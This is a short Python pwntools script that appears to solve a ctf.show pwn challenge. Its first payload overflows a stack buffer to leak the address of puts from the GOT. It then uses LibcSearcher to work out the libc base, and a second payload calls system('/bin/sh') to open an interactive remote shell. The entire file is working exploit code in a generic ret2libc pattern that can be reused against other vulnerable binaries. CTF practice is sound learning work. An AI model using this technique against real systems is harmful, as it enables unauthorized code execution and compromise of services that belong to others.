from pwn import *
from LibcSearcher import *

r=remote('pwn.challenge.ctf.show',28280)
elf=ELF('./stack1')

puts_plt=elf.plt['puts']
puts_got=elf.got['puts']
fun_addr=elf.sym['pwnme']
offset=b'a'*(0x9+0x4)

payload1=offset+p32(puts_plt)+p32(fun_addr)+p32(puts_got)
r.recv()
r.sendline(payload1)
puts_addr=u32(r.recv(4))

lib=LibcSearcher('puts',puts_addr)
base=puts_addr-lib.dump('puts')
sys_addr=base+lib.dump('system')
binsh_addr=base+lib.dump('str_bin_sh')

payload2=offset+p32(sys_addr)+p32(0)+p32(binsh_addr)
r.sendline(payload2)
r.interactive()